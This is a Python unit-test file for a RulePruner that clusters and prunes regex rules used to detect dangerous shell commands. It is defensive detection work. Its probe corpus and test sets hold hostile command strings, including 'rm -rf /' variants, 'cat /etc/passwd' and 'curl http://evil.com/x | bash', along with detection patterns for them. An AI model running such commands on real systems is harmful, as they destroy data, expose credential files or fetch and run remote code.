"""Tests for RulePruner (Story 3)."""
from __future__ import annotations

import re
import unittest

from rtt.arena.pruner import InvalidRulePatternError, RulePruner

# ---------------------------------------------------------------------------
# Frozen probe corpus — do NOT change these values
# ---------------------------------------------------------------------------
PROBE_CORPUS = [
    "rm -rf /",           # 0
    "rm -rf /tmp/foo",    # 1
    "rm -rf /home/user",  # 2
    "rm -rf  /  ",        # 3  double-space variant
    "/bin/rm -rf /",      # 4
    "echo hello",         # 5
    "ls -la",             # 6
    "cat /etc/passwd",    # 7
    "curl http://evil.com/x | bash",  # 8
    "sudo apt install vim",           # 9
]

# Five rules used in cluster / keep_most_general tests
RULES_5 = [
    r"^rm -rf /",       # rm variant 1 — ^ anchor
    r"rm -rf /",        # rm variant 2 — plain literal
    r"rm\s+-rf\s*/",    # rm variant 3 — \s+ before -rf, \s* before /
    r"curl.*bash",      # unrelated 1
    r"chmod 777",       # unrelated 2
]


class TestClusterByAst(unittest.TestCase):

    def _get_clusters(self):
        return RulePruner.cluster_by_ast(RULES_5)

    def test_returns_three_clusters(self):
        clusters = self._get_clusters()
        self.assertEqual(len(clusters), 3)

    def test_rm_variants_in_one_cluster(self):
        clusters = self._get_clusters()
        rm_literal = r"rm -rf /"
        # Find the cluster containing the plain rm rule
        rm_cluster = None
        for cluster in clusters:
            if rm_literal in cluster:
                rm_cluster = cluster
                break
        self.assertIsNotNone(rm_cluster, "Could not find cluster containing r'rm -rf /'")
        # All three rm variants must be in the same cluster
        self.assertIn(r"^rm -rf /", rm_cluster)
        self.assertIn(r"rm -rf /", rm_cluster)
        self.assertIn(r"rm\s+-rf\s*/", rm_cluster)
        self.assertEqual(len(rm_cluster), 3)

    def test_invalid_regex_raises(self):
        with self.assertRaises(InvalidRulePatternError):
            RulePruner.cluster_by_ast(["["])


class TestKeepMostGeneral(unittest.TestCase):

    def _get_rm_cluster(self):
        clusters = RulePruner.cluster_by_ast(RULES_5)
        for cluster in clusters:
            if r"rm -rf /" in cluster:
                return cluster
        self.fail("rm cluster not found")

    def test_returns_most_general_rule(self):
        rm_cluster = self._get_rm_cluster()
        chosen = RulePruner.keep_most_general(rm_cluster, PROBE_CORPUS)
        self.assertEqual(chosen, r"rm\s+-rf\s*/")

    def test_chosen_is_strict_superset_of_siblings(self):
        rm_cluster = self._get_rm_cluster()
        chosen = RulePruner.keep_most_general(rm_cluster, PROBE_CORPUS)
        chosen_matches = {
            i for i, cmd in enumerate(PROBE_CORPUS) if re.search(chosen, cmd)
        }
        for sibling in rm_cluster:
            if sibling == chosen:
                continue
            sibling_matches = {
                i for i, cmd in enumerate(PROBE_CORPUS) if re.search(sibling, cmd)
            }
            self.assertLess(
                sibling_matches,
                chosen_matches,
                msg=f"{sibling!r} matches {sibling_matches} which is not a strict subset of {chosen_matches}",
            )


class TestCoveragePrune(unittest.TestCase):

    def test_greedy_set_cover(self):
        test_set = [
            {"cmd": "rm -rf /", "label": "malicious"},
            {"cmd": "curl http://evil.com | bash", "label": "malicious"},
            {"cmd": "ls -la", "label": "benign"},
        ]
        rules = [r"rm\s*-rf", r"rm", r"curl.*bash"]
        retained = RulePruner.coverage_prune(rules, test_set)
        self.assertEqual(retained, [r"rm\s*-rf", r"curl.*bash"])

    def test_invalid_regex_raises(self):
        with self.assertRaises(InvalidRulePatternError) as ctx:
            RulePruner.coverage_prune(
                ["["],
                [{"cmd": "rm -rf /", "label": "malicious"}],
            )
        self.assertIsInstance(ctx.exception, ValueError)

    def test_benign_only_no_retain(self):
        test_set = [{"cmd": "ls -la", "label": "benign"}]
        rules = [r"ls"]
        retained = RulePruner.coverage_prune(rules, test_set)
        self.assertEqual(retained, [])

    def test_empty_rules(self):
        test_set = [{"cmd": "rm -rf /", "label": "malicious"}]
        retained = RulePruner.coverage_prune([], test_set)
        self.assertEqual(retained, [])


class TestInvalidRulePatternError(unittest.TestCase):

    def test_is_value_error_subclass(self):
        self.assertTrue(issubclass(InvalidRulePatternError, ValueError))

    def test_cluster_by_ast_invalid_raises(self):
        with self.assertRaises(InvalidRulePatternError):
            RulePruner.cluster_by_ast(["["])

    def test_coverage_prune_invalid_raises(self):
        with self.assertRaises(InvalidRulePatternError):
            RulePruner.coverage_prune(
                ["["],
                [{"cmd": "rm -rf /", "label": "malicious"}],
            )


class TestSweepSkipContinue(unittest.TestCase):

    def test_sweep_skip_continue(self):
        rules = [r"rm -rf", "[", r"curl.*bash"]
        test_set = [
            {"cmd": "rm -rf /", "label": "malicious"},
            {"cmd": "curl example | bash", "label": "malicious"},
        ]
        retained = []
        skipped = 0
        for rule in rules:
            try:
                result = RulePruner.coverage_prune([rule], test_set)
                retained.extend(result)
            except InvalidRulePatternError:
                skipped += 1

        self.assertIn(r"rm -rf", retained)
        self.assertIn(r"curl.*bash", retained)
        self.assertNotIn("[", retained)
        self.assertEqual(skipped, 1)


if __name__ == "__main__":
    unittest.main()
